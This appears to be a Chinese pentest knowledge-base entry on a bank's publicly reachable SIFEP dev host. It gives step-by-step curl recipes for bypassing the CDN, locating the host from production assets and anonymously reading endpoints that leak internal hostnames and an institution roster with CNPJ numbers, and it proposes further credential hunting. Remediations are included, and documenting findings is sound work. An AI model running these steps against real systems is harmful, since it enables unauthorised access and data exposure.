# SIFEP 开发主机公网暴露 + 匿名配置/名册读取

> 打点对象：某银行 SIFEP 体系的 dev 主机（`des.<site>.<bu>.<org>`），与生产门户/后台同族但独立部署。
> 相关条目（勿重复造条）：
> - 生产同族匿名 ente 名册 → `/v1` 按 CNPJ 批量实名档案：kb 1645
> - RBAC 元数据面（permissao / perfil / tipoUsuario）：kb 1586
> - 同主机 Jackson 异常回显字段清单：kb 1566；`/sifep-portal/ws/generic/*` 未授权写：kb 1570
> - 同族 certificate 头客户端证书伪造：kb 1578；`esqueciSenha` 匿名发信/中继：kb 1591

## 0. 结论

公网可解析的一台 dev 主机，443 上并列暴露三套内部应用，且零凭据可读两个配置/数据端点：

| 入口 | 返回 | 价值 |
|---|---|---|
| `GET /` | 200 / 48B `<h1>Apache Index</h1>`，`Server: Apache/2.4.6 (Unix)` | 确认是独立（非生产）实例 |
| `GET /sipca/` | 200 / ~786B，`<title>SIPCA - Serviço de Parametrização Caixa</title>` | 参数化服务 = 系统配置面 |
| `GET /sisap/` | 200 / ~853B，`<title>SISAP - Sistema de Anúncios de Propaganda</title>` | 内部广告系统 dev 实例 |
| `GET /sifep/ws/ambienteres/url` | 200 / ~236B，回吐两台内网主机 URL | **内部命名/拓扑泄露（本条目核心新点）** |
| `GET /sifep/ws/enteExterno/listarEnteExternoContratoConsultoria` | 200 / 数十 KB，`totalRecords=159` | 真实机构名册匿名外泄 |

## 1. 前置条件

1. dev 主机域名可公网解析（DNS A 记录指向源站 IP）。
2. 零账号、零 Cookie、零 Authorization、零 `authCode`。
3. 必须直连源站：`curl --noproxy '*' --resolve <host>:443:<origin_ip>` 或 Python 原生 `socket + ssl`（SNI 固定）。
   走 mitmproxy / 系统代理 / CDN 边缘会得到 403/502 或假 200 —— 本类第一误报源。
4. 只发只读 GET；批量/枚举间隔 ≥1s。

## 2. 怎么找到这台 dev 主机

不要暴力猜子域，生产前端会自己泄露：

```bash
curl -sk --noproxy '*' https://www.<prod-portal>/sifep-portal/ -o portal.html
grep -o 'https://[^"]*\.mobilidade\.[^"/]*' portal.html | sort -u
# 典型命中：<link rel="icon" href="https://des.<site>.<bu>.<org>/favicon.ico">
curl -sk --noproxy '*' https://www.<prod-portal>/sifep-portal/main.<hash>.js -o main.js
grep -oc 'des\.<site>\.<bu>\.<org>' main.js   # 本例 8 次
```

判据：favicon 指向一个与当前门户不同域的 `des.*` 主机 ⇒ 高概率是开发环境。

## 3. 步骤与判据

### 3.1 定性：是独立 dev 实例

```bash
H=des.<site>.<bu>.<org>; IP=<origin_ip>
C="curl -sk --noproxy '*' --resolve $H:443:$IP"
$C https://$H/ -o - -w '\n%{http_code} %{size_download}\n'
```

```
HTTP/1.1 200 OK
Server: Apache/2.4.6 (Unix)
Content-Length: 48

<h1>Apache Index</h1>
```

对照：生产门户首页是 SIFEP 应用页，不是 Apache 默认索引页。

### 3.2 同机三套应用

```bash
$C https://$H/sipca/  -o - -w '\n%{http_code} %{size_download}\n'
# 200 ~786B  <title>SIPCA - Serviço de Parametrização Caixa</title>  <base href="/sipca/">
$C https://$H/sisap/  -o - -w '\n%{http_code} %{size_download}\n'
# 200 ~853B  <title>SISAP - Sistema de Anúncios de Propaganda</title>
```

判据：两个独立 context 各自返回不同应用首页 ⇒ 同一台 dev 上并列部署了多套内部系统（攻击面叠加）。

### 3.3 匿名读实例配置，回吐内网主机名

```bash
$C https://$H/sifep/ws/ambienteres/url
```

```json
{"urlsicpu":"https://des.central.<site>.<bu>.<org>/sicpu/",
 "url":"https://des.analytics.<site>.<bu>.<org>/analytics/"}
```

判据（两步都要做）：

1. 200 + 合法 JSON + 字段名是业务语义（`urlsicpu` / `url`），不是 SPA index.html；
2. 对回吐的两个主机名做 DNS 复核，**无公网 A 记录**（NO-ANSWER）⇒ 泄露的是真实仅内网可达的主机命名。

```bash
for n in des.central.<site>.<bu>.<org> des.analytics.<site>.<bu>.<org>; do
  echo -n "$n -> "; curl -s "https://dns.google/resolve?name=$n&type=A" | head -c 200; echo
done
```

### 3.4 匿名批量名录

```bash
$C https://$H/sifep/ws/enteExterno/listarEnteExternoContratoConsultoria
```

```json
{"temErro":false,"totalRecords":159,
 "data":[{"id":1,"cnpj":"00.360.305/0001-04","enteExterno":"<法人全称>"},
         {"id":3,"cnpj":"13.128.780/0001-00","enteExterno":"<法人全称>"}]}
```

判据：`temErro:false` + `totalRecords` 与 `data[]` 长度一致 + `id` 有跨度且 CNPJ 互不相同 ⇒ 真实机构名册，不是桩数据。
报告里一律脱敏法人全称，CNPJ 可保留掩码形态作量级证据。

### 3.5 必须做的两项对照

| 对照 | 做法 | 为什么 |
|---|---|---|
| dev ≠ 生产 | 同一名录端点打生产门户，比较行数/字节数（本例 159 行/24613B vs 526 行/94624B） | 证明两套独立库，不能把 dev 行数当「全量客户」 |
| 匿名性 | 加/不加 `authCode: 4` 或伪造 Cookie 各打一次，比较状态码+长度+body md5 | 证明与前端常量/会话无关 |

### 3.6 量级口径

```
159 行 / 159 个不同 CNPJ  → 判「真实机构名录匿名单发可读」
不成立：≥1000 条、可自由遍历、客户账号全集导出
```

## 4. 失败/误判常见原因

| 现象 | 原因与处置 |
|---|---|
| 403 / 502 / 假 200 | 走了代理或 CDN 边缘；改 `--noproxy '*' --resolve` 直连源站 IP + SNI |
| 200 但正文是 SPA index.html | context 打错（`/sifep/ws` / `/sifep-portal/ws` / `/v1` 三套并存） |
| `data:[]` 或 404 | 端点名拼写（`enteExterno` 驼峰、`ContratoConsultoria` 全拼、`ambienteres` 全小写） |
| 回吐的内网主机解析失败 | 正常现象，说明它只在内部 DNS 里有记录——这正是泄露的证据 |
| 用生产结论解释 dev | 两套库、两套鉴权，量级与可遍历性结论不可互换 |

## 5. 影响与后续方向

- 内部主机命名（`des.central` / `des.analytics`）与 dev 面被公开，等于把内部开发拓扑交给攻击者做后续定位；
- 真实机构名录（含 CNPJ + 法人全称）匿名批量外泄，可拼成社工/钓鱼/对账欺诈的目标名单；
- `/sipca/` 是「参数化服务」，dev 实例常存系统参数、下游地址甚至凭据 —— 只读式枚举其前端 bundle 里的接口清单是高性价比下一步（严禁对 dev 做写操作）。

## 6. 处置建议

- dev/测试域禁止公网 A 记录；必须暴露时上 IP 白名单 + mTLS，并与生产域名分区；
- 前端产物不要硬编码 dev 主机名（favicon / main.js 都要检查）；
- `/sifep/ws/ambienteres/*` 与名录端点纳入统一鉴权，配置类接口只允许服务端调用、不回吐内部 URL；
- 全量名录禁止无分页单发返回，按调用方权限做字段最小化。